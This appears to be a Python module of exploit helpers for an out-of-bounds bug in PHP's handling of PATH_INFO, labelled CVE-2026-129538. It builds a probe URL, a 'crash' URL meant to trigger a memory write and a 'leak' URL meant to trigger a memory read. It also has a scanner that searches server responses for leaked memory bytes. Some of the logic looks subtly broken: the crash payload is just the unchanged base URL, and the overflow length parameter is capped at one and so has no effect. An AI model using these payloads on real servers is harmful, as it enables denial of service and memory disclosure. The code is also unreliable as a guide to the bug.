"""Payload generators for CVE-2026-129538 PATH_INFO OOB exploitation."""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import Enum


class PathInfoMode(Enum):
    CHECK = "check"
    CRASH = "crash"
    LEAK = "leak"


@dataclass(frozen=True)
class PathInfoPayload:
    url: str
    method: str
    description: str


_NON_PRINTABLE_RE = re.compile(r"[\x00-\x08\x0e-\x1f\x7f-\x9f]")


def build_check_path(base_url: str) -> PathInfoPayload:
    """Build a lightweight probe that detects whether cgi.fix_pathinfo rewrites PATH_INFO.

    Sends a request with a known PATH_INFO suffix and checks whether the
    server returns it unmodified, rewrites it, or crashes.
    """
    url = base_url.rstrip("/") + "/P2S_pathinfo_check"
    return PathInfoPayload(
        url=url,
        method="GET",
        description="PATH_INFO rewrite probe (non-destructive)",
    )


def build_crash_path(base_url: str) -> PathInfoPayload:
    """Build a URL whose PATH_INFO triggers an OOB write in init_request_info().

    The vulnerability fires when the path removed from SCRIPT_FILENAME is
    longer than the supplied PATH_INFO.  An empty PATH_INFO after a script
    path that the server rewrites to a longer filesystem path satisfies this.
    """
    url = base_url.rstrip("/")
    return PathInfoPayload(
        url=url,
        method="GET",
        description="OOB write trigger via empty PATH_INFO after rewrite",
    )


def build_leak_path(base_url: str, overflow_len: int = 128) -> PathInfoPayload:
    """Build a URL whose PATH_INFO triggers an OOB read in init_request_info().

    The resulting PATH_INFO in $_SERVER may contain bytes from adjacent
    memory if the server echoes it back or logs it.
    """
    short_pathinfo = "/x" * min(overflow_len, 1)
    url = base_url.rstrip("/") + short_pathinfo
    return PathInfoPayload(
        url=url,
        method="GET",
        description=f"OOB read trigger with minimal PATH_INFO (overflow target {overflow_len})",
    )


def detect_leaked_memory(response_body: str) -> list[str]:
    """Scan a response body for signs of leaked process memory.

    Returns a list of human-readable indicators found (empty if none).
    """
    indicators: list[str] = []

    non_printable = _NON_PRINTABLE_RE.findall(response_body)
    if len(non_printable) >= 3:
        hex_chars = " ".join(f"0x{ord(c):02X}" for c in non_printable[:8])
        indicators.append(f"Non-printable bytes in response: {hex_chars}")

    if "\x00" in response_body:
        indicators.append("Null bytes detected (possible heap/stack data)")

    elf_magic = b"\x7fELF"
    if elf_magic.decode("latin-1") in response_body:
        indicators.append("ELF magic bytes detected in response")

    if "PATH_INFO" in response_body or "PATH_TRANSLATED" in response_body:
        for line in response_body.splitlines():
            if ("PATH_INFO" in line or "PATH_TRANSLATED" in line) and _NON_PRINTABLE_RE.search(
                line
            ):
                indicators.append(f"Memory leak in server variable: {line[:120]}")
                break

    return indicators
